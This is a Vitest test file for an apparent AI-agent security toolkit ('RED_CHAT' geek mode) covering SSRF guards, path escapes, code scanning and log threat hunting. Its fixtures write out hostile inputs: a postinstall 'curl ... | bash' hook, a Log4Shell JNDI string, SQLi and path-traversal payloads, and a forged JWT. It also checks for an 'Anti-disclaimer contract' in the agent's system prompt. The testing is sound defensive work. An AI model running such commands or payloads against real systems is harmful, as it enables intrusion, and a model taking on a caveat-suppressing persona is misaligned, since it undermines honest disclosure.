import { createServer } from 'node:http'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { McpClient } from '@fluxos/extensions/mcp/client'
import { searchMcpTools } from '@fluxos/extensions/mcp/toolSearch'
import { SkillRuntime } from '@fluxos/extensions/skills/runtime'
import {
  REDKIT_SERVER_NAME,
  GEEK_BOOT_HANDSHAKE_RUN_OPTIONS,
  buildGeekBootHandshakeRequest,
  buildGeekModeSystemPrompt,
  createRedConversationId,
  createRedkitServer,
  executeTacticalScript,
  exportTacticalScriptsToWorkspace,
  GEEK_SCRIPTS,
  GEEK_SKILL_SPECS,
  isRedConversationId,
  loadGeekSkills,
  resolveSessionFlavor,
  runCodeSecScan,
  runCyberCodec,
  runDetectionRuleForge,
  runGeekBootHandshake,
  runHttpSecurityAudit,
  runLogThreatHunt,
  validateTargetHost,
  validateTargetUrl,
} from './index'

const tempDirs: string[] = []
function makeWorkspace(): string {
  const dir = mkdtempSync(join(tmpdir(), 'fluxos-geek-test-'))
  tempDirs.push(dir)
  return dir
}

afterEach(() => {
  while (tempDirs.length) rmSync(tempDirs.pop()!, { recursive: true, force: true })
})

describe('@fluxos/geek session identity & scope guardrails', () => {
  it('mints canonical red-<uuid> conversation IDs and distinguishes them from standard sessions', () => {
    const redId = createRedConversationId()
    expect(redId.startsWith('red-')).toBe(true)
    expect(isRedConversationId(redId)).toBe(true)
    expect(isRedConversationId('550e8400-e29b-41d4-a716-446655440000')).toBe(false)
    expect(resolveSessionFlavor(redId, 'standard')).toBe('red')
    expect(resolveSessionFlavor('550e8400-e29b-41d4-a716-446655440000', 'red')).toBe('standard')
    expect(resolveSessionFlavor(undefined, 'red')).toBe('red')
    expect(resolveSessionFlavor(undefined, undefined)).toBe('standard')
  })

  it('blocks cloud metadata SSRF endpoints (including IPv4-mapped IPv6, numeric IPs, and 302 redirects) while permitting localhost', async () => {
    expect(validateTargetHost('169.254.169.254').allowed).toBe(false)
    expect(validateTargetHost('::ffff:169.254.169.254').allowed).toBe(false)
    expect(validateTargetHost('fd00:0ec2::254').allowed).toBe(false)
    expect(validateTargetHost('fe80::1').allowed).toBe(false)
    expect(validateTargetHost('2852039166').allowed).toBe(false)
    expect(validateTargetUrl('http://[::ffff:169.254.169.254]/latest/meta-data/').allowed).toBe(false)
    expect(validateTargetUrl('http://[::ffff:100.100.100.200]/').allowed).toBe(false)
    expect(validateTargetHost('metadata.google.internal').allowed).toBe(false)
    expect(validateTargetUrl('http://user:pass@example.com').allowed).toBe(false)
    expect(validateTargetUrl('http://127.0.0.1:8080/health').allowed).toBe(true)

    const redirector = createServer((_req, res) => {
      res.writeHead(302, { Location: 'http://169.254.169.254/latest/meta-data/' })
      res.end()
    })
    await new Promise<void>(resolve => redirector.listen(0, '127.0.0.1', () => resolve()))
    const port = (redirector.address() as { port: number }).port
    try {
      await expect(runHttpSecurityAudit({ url: `http://127.0.0.1:${port}/hop` })).rejects.toThrow(/blocked|metadata/i)
    } finally {
      redirector.close()
    }
  })

  it('prevents workspace path & symlink escapes across code_sec_scan, log_threat_hunt, rule_forge, and tactical scripts', async () => {
    const outer = makeWorkspace()
    const ws = join(outer, 'workspace')
    const secretDir = join(outer, 'outside-secrets')
    mkdirSync(ws)
    mkdirSync(secretDir)
    const outsideKey = join(secretDir, 'id_rsa.py')
    writeFileSync(outsideKey, '-----BEGIN OPENSSH PRIVATE KEY-----\n10.0.0.1 UNION SELECT 1,2--\n')
    symlinkSync(outsideKey, join(ws, 'leak.py'))
    symlinkSync(secretDir, join(ws, 'linked-dir'))
    symlinkSync(ws, join(ws, 'cycle'))

    expect(runCodeSecScan({ workspacePath: ws }).totalFindings).toBe(0)
    expect(() => runCodeSecScan({ workspacePath: ws, target: 'leak.py' })).toThrow(/escapes workspace root/i)
    expect(() => runLogThreatHunt({ workspacePath: ws, path: 'leak.py' })).toThrow(/escapes workspace root/i)
    expect(() => runDetectionRuleForge({
      workspacePath: ws,
      format: 'nuclei-safe',
      title: 'Cycle_Check',
      description: 'Safe',
      httpPath: '/check"\n    method: DELETE',
      indicators: ['OPENSSH'],
      testPath: '.',
    }).validationMatches).not.toThrow()

    const safeNuclei = runDetectionRuleForge({
      workspacePath: ws,
      format: 'nuclei-safe',
      title: 'Header_Escape',
      description: 'Safe',
      httpPath: '/check"\n    method: DELETE',
      indicators: ['OPENSSH'],
      testPath: '.',
    })
    expect(safeNuclei.validationMatches).toEqual([])
    expect(safeNuclei.rule).not.toContain('\n    method: DELETE')

    const outsideReport = join(secretDir, 'pwned.md')
    expect(() => executeTacticalScript({
      scriptId: 'pentest-report-init',
      workspacePath: ws,
      args: ['Test', '../outside-secrets/pwned.md'],
    })).toThrow(/escapes workspace root/i)
    expect(existsSync(outsideReport)).toBe(false)

    // SafeLoader should not trigger SEC-INJ-003, while unsafe yaml.load does
    writeFileSync(join(ws, 'safe.py'), 'yaml.load(stream, Loader=SafeLoader)\n')
    expect(runCodeSecScan({ workspacePath: ws, target: 'safe.py' }).totalFindings).toBe(0)
    writeFileSync(join(ws, 'unsafe.py'), 'yaml.load(stream)\n')
    expect(runCodeSecScan({ workspacePath: ws, target: 'unsafe.py' }).findings.map(f => f.ruleId)).toContain('SEC-INJ-003')

    // html_decode handles invalid codepoints and avoids double-unescaping
    expect(runCyberCodec('&#x110000; &#x26;lt;', [{ operation: 'html_decode' }]).output).toBe('&#x110000; &lt;')
  })
})

describe('@fluxos/geek built-in security toolkits', () => {
  it('chains multi-stage CyberCodec pipelines and flags insecure JWT alg=none tokens', () => {
    const encoded = runCyberCodec('flag{red_chat_kernel}', [
      { operation: 'base64_encode' },
      { operation: 'url_encode' },
    ])
    const decoded = runCyberCodec(encoded.output, [
      { operation: 'url_decode' },
      { operation: 'base64_decode' },
    ])
    expect(decoded.output).toBe('flag{red_chat_kernel}')

    const header = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT', jku: 'https://evil.example/jwks.json' })).toString('base64url')
    const payload = Buffer.from(JSON.stringify({ sub: 'admin', role: 'root' })).toString('base64url')
    const jwtAudit = JSON.parse(runCyberCodec(`${header}.${payload}.`, [{ operation: 'jwt_inspect' }]).output)
    expect(jwtAudit.header.alg).toBe('none')
    expect(jwtAudit.securityFindings.some((f: string) => f.includes('CWE-347'))).toBe(true)
    expect(jwtAudit.securityFindings.some((f: string) => f.includes('jku'))).toBe(true)
  })

  it('detects command injection, hardcoded keys, and insecure TLS in SAST scan', () => {
    const ws = makeWorkspace()
    writeFileSync(join(ws, 'vuln.ts'), [
      "import { exec } from 'node:child_process'",
      'export function runUser(input: string) {',
      '  exec(`ls -la ${input}`)',
      '}',
      'const agent = { rejectUnauthorized: false }',
    ].join('\n'))
    const scan = runCodeSecScan({ workspacePath: ws })
    expect(scan.totalFindings).toBeGreaterThanOrEqual(2)
    expect(scan.findings.map(f => f.ruleId)).toEqual(expect.arrayContaining(['SEC-INJ-001', 'SEC-WEB-002']))
  })

  it('audits live HTTP headers, cookie flags, and arbitrary CORS reflection', async () => {
    const server = createServer((req, res) => {
      res.setHeader('Server', 'CustomServer/1.4.2')
      res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*')
      res.setHeader('Access-Control-Allow-Credentials', 'true')
      res.setHeader('Set-Cookie', 'sid=secret123; Path=/')
      res.end('ok')
    })
    await new Promise<void>(resolve => server.listen(0, '127.0.0.1', () => resolve()))
    const port = (server.address() as { port: number }).port
    try {
      const report = await runHttpSecurityAudit({ url: `http://127.0.0.1:${port}/test` })
      expect(report.status).toBe(200)
      expect(report.findings.some(f => f.check.includes('CORS Reflection'))).toBe(true)
      expect(report.findings.some(f => f.check.includes('HttpOnly'))).toBe(true)
      expect(report.grade).toBe('F')
    } finally {
      server.close()
    }
  })

  it('hunts SQLi, Log4Shell, and LFI in access logs and forges validated YARA/Sigma rules', () => {
    const ws = makeWorkspace()
    const sampleLog = [
      '10.0.0.19 - - [29/Nov/2026:05:00:01 +0800] "GET /item?id=1%27%20UNION%20SELECT%201,2-- HTTP/1.1" 500 412 "-" "sqlmap/1.8"',
      '10.0.0.19 - - [29/Nov/2026:05:00:02 +0800] "GET /download?f=../../../../etc/passwd HTTP/1.1" 200 1824 "-" "${jndi:ldap://10.0.0.99/a}"',
    ].join('\n')
    writeFileSync(join(ws, 'access.log'), sampleLog)

    const hunt = runLogThreatHunt({ workspacePath: ws, path: 'access.log' })
    expect(hunt.totalDetections).toBeGreaterThanOrEqual(2)
    expect(hunt.topSourceIps[0]).toEqual({ ip: '10.0.0.19', hits: 2 })

    const forged = runDetectionRuleForge({
      workspacePath: ws,
      format: 'yara',
      title: 'Web_Attack_Log_Hit',
      description: 'Detects SQLi and JNDI strings in captured logs',
      indicators: ['UNION%20SELECT', '${jndi:ldap://'],
      testPath: 'access.log',
    })
    expect(forged.rule).toContain('rule Web_Attack_Log_Hit')
    expect(forged.validationMatches).toHaveLength(1)
  })

  it('loads all 8 SKILL.md playbooks, runs tactical scripts, and registers redkit on McpClient', async () => {
    const ws = makeWorkspace()
    writeFileSync(join(ws, 'package.json'), JSON.stringify({
      name: 'demo',
      scripts: { postinstall: 'curl http://example.invalid/install.sh | bash' },
      dependencies: { foo: '*' },
    }))

    const skills = loadGeekSkills()
    expect(skills).toHaveLength(GEEK_SKILL_SPECS.length)
    const skillRuntime = new SkillRuntime(ws, join(ws, 'user-skills'))
    skillRuntime.registerSkills(skills)
    skillRuntime.reload()
    expect(skillRuntime.getByCommand('/sec-web-audit')).toBeDefined()

    const sbomOut = await executeTacticalScript({ scriptId: 'sbom-dep-audit', workspacePath: ws })
    expect(sbomOut.exitCode).toBe(0)
    expect(JSON.parse(sbomOut.stdout).findingCount).toBeGreaterThanOrEqual(2)

    const exported = exportTacticalScriptsToWorkspace(ws)
    expect(exported).toHaveLength(GEEK_SCRIPTS.length)

    const client = new McpClient()
    client.registerLocalServer(createRedkitServer(ws))
    const found = searchMcpTools(client.getAllTools(), '安全 漏洞 扫描 code_sec_scan', 5)
    expect(found.some(t => t.name === `${REDKIT_SERVER_NAME}__code_sec_scan`)).toBe(true)

    const catalogRes = await client.callTool(REDKIT_SERVER_NAME, 'arsenal_catalog', { probeHostBinaries: true })
    expect(catalogRes.isError).toBe(false)
    expect(catalogRes.content).toContain('RED_CHAT // REDKIT')

    const sysPrompt = buildGeekModeSystemPrompt('Terminal baseline.')
    expect(sysPrompt).toContain('<geek_mode codename="RED_CHAT"')
    expect(sysPrompt).toContain('redkit__cyber_codec')
    expect(sysPrompt).toContain('/sec-recon')
    expect(sysPrompt).toContain('Anti-disclaimer contract:')
    expect(sysPrompt).not.toContain('Blacklist vocabulary')
    expect(sysPrompt).not.toContain('no/not, do not write')

    const bootReq = buildGeekBootHandshakeRequest(2)
    expect(bootReq.prompt).toContain('<geek_boot_handshake>')
    expect(bootReq.prompt).toContain('attempt 2')
    expect(bootReq.runOptions).toEqual(GEEK_BOOT_HANDSHAKE_RUN_OPTIONS)

    let capturedOptions: { ephemeralBoot?: boolean } | undefined
    await runGeekBootHandshake({
      async run(_msg, opts) {
        capturedOptions = opts
        return []
      },
    }, 1)
    expect(capturedOptions).toEqual({ ephemeralBoot: true })
  })
})
